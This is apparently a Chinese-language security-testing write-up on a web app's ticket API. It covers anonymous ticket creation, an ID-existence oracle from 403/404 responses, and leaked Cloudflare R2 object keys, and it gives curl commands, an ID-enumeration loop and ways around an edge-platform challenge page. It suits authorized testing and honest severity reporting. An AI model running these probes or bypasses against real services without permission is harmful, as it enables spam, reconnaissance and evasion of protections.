# 工单接口免登录建单 + 工单 ID 三态存在性 oracle + Cloudflare R2 附件对象键泄露

## 结论（三条事实，分开写）
1. **`POST /api/tickets` 无会话即可建单**：无验证码、无频控，连续 6 次全 200，响应回吐自增 `ticketId` 与 `ticketNumber`。
2. **`GET /api/tickets/{id}` 三态稳定分叉**：本人单 200 / 他人存在单 403「无权查看」/ 不存在 404「工单不存在」；未登录 401。⇒ 任意自注册账号可全站枚举工单 ID 是否存在；工单 ID 连续递增，可推算业务量级。
3. **本人单详情回吐附件 `r2Key`**：泄露 Cloudflare R2 桶内键命名规则（`<app>/tickets/<ticketId>/<来源标识>-<uuid>-<filename>`）与 30 天 `expiresAt`。**仅命名泄露**，未取得下载 URL。

## 前置条件
- `curl --noproxy '*'` 直连。主域被边缘平台的 Security Checkpoint 拦（响应头 `x-<平台>-mitigated: challenge`）时，用 `--resolve <host>:443:<源站IP>` 钉源站，或换同 deployment 的默认部署域 `<project>.<平台默认域>`（多数 Next.js 部署同时挂着默认域且不套质询）。
- 判定三态需要一个**自建普通账号**的会话 Cookie（零成本注册：`send-verification` → 一次性邮箱收真码 → `verify-email` → `signup` → `login`）。
- 请求节奏 ≥2s，避免把限流误判成业务分叉。

## 步骤 0：匿名建单（主判据）
```bash
H='https://www.<主域>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS --noproxy '*' -A "$UA" -X POST "$H/api/tickets" \
  -F 'category=other' \
  -F 'subject=anon-test' \
  -F 'description=anon' \
  -F 'contactEmail=x@example.com' \
  -w '\n[%{http_code} %{size_download}]\n'
# 期望：200 {"success":true,"message":"工单提交成功","data":{"ticketNumber":"TK...","ticketId":2633}}
```
判据：
- 响应体是业务 JSON（不是 SPA HTML / WAF 挑战页）；
- 回吐自增 `ticketId`；
- **连打 6 次全部 200，无验证码 / 无 429 / 无滑块**。出现任一防护即本条不成立。

⚠ 端点吃 `multipart/form-data`；用 `-d '{"...":...}'` 会 400，别误判成"接口不存在"。

## 步骤 1：本人单正控
```bash
curl -sS --noproxy '*' -A "$UA" -H "Cookie: sb-<project>-auth-token=<本人会话>" \
  "$H/api/tickets/<本人单id>" -w '\n[%{http_code}]\n'
# 期望 200：ticket 全字段 + messages[].attachments[]
```

## 步骤 2：三态 oracle（核心）
```bash
# a. 他人单（不在本人清单里的 id）
curl -sS --noproxy '*' -A "$UA" -H "Cookie: <本人会话>" -o a.txt -w '%{http_code} %{size_download}\n' "$H/api/tickets/<他人单id>"
#   期望 403 {"success":false,"message":"无权查看"}（响应体无 data，仅 42B 量级）

# b. 不存在的 id
curl -sS --noproxy '*' -A "$UA" -H "Cookie: <本人会话>" -o b.txt -w '%{http_code} %{size_download}\n' "$H/api/tickets/999999"
#   期望 404 {"success":false,"message":"工单不存在"}

# c. 未登录基线
curl -sS --noproxy '*' -A "$UA" -o c.txt -w '%{http_code} %{size_download}\n' "$H/api/tickets/<任一id>"
#   期望 401 {"success":false,"message":"请先登录"}
```
判据：403 与 404 的**状态码 + 文案 + 字节数**都能稳定区分，同一组合重复 3 轮一致。c 步用来排除「任何人可读工单内容」的误判。

## 步骤 3：证明 ID 连续、可推算量级
建单前后逐号探测（如 2631→2637），`403/200/404` 的分布应与建单顺序一致；对 1 / 2 / 100 / 1000 等小号应回 403（说明历史上确实存在）。若 ID 是雪花/分段式，则只能证明"存在性判定"，不能推算总量。

批量抽样（估量级用，别全量爬）：
```bash
for id in $(seq 2630 2640); do
  c=$(curl -sS --noproxy '*' -o /dev/null -A "$UA" -H "Cookie: <本人会话>" -w '%{http_code}' "$H/api/tickets/$id")
  echo "$id $c"; sleep 2
done
# 200=本人单 / 403=他人存在单 / 404=空洞
```

## 步骤 4：附件 R2 键泄露
本人单详情 `messages[].attachments[]` 里应有：
```json
{"mime":"text/plain","name":"probe.txt","size":30,
 "r2Key":"<app>/tickets/2634/<来源标识>-<uuid>-<原始文件名>",
 "expiresAt":"2026-12-10T22:15:13.137Z"}
```
可读出：R2 桶内键命名规则（桶前缀 / 业务目录 / ticketId / 来源标识-uuid-原文件名）与 30 天留存策略。

**上限必须如实写**：仅有 `r2Key` 字符串，没有下载 URL；若逐个尝试常见附件路径（`/api/tickets/{id}/attachments`、`/api/attachments/{aid}`、`/api/download?key=` 等）全 404，就只能定性为"内部存储布局命名泄露"，**不能写成"可读他人附件"**。

## 失败 / 误判的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 匿名 POST 回 401/403 | 该端点已加登录门 ⇒ "免登录建单"不成立，换目标 |
| 出现验证码 / 429 | 有反自动化 ⇒ 本条不成立；不要用打码绕过后再把结果当"零防护" |
| POST 回 400 | 用了 JSON 而非 multipart，或字段名不对（category/subject/description/contactEmail） |
| 所有 id 返回同一状态码 | 无三态分叉 ⇒ oracle 不成立 |
| 200 但 body 是 SPA HTML / 挑战页 | 不是业务响应，先排除边缘拦截（换默认部署域 / 钉源站 IP） |
| 403 但响应体很大且含 ticket 全字段 | 那是真正的越权读取，等级要上调；本条的 403 是 42B 空 data |
| 只有 403/404 两种、缺 401 | 未登录基线的门文案可能不同（有的回 403），记录实际文案即可，别硬套 401 |

## 影响与定性
- 写面：匿名可向业务库无限写工单（无频控）→ 垃圾工单 / 客服队列污染 / 存储与告警噪声。
- 读面：仅「该 id 是否存在」一比特，不含他人任何字段 ⇒ **不是越权读取**，按 low 记。
- 泄露：内部 R2 键命名规则 + 30 天留存策略（供后续对象读面侦察用）。
- 管理面若 `admin.<主域>/api/tickets`、`/api/stats` 无凭据一律 401，说明后台未暴露，不要写"后台可读工单"。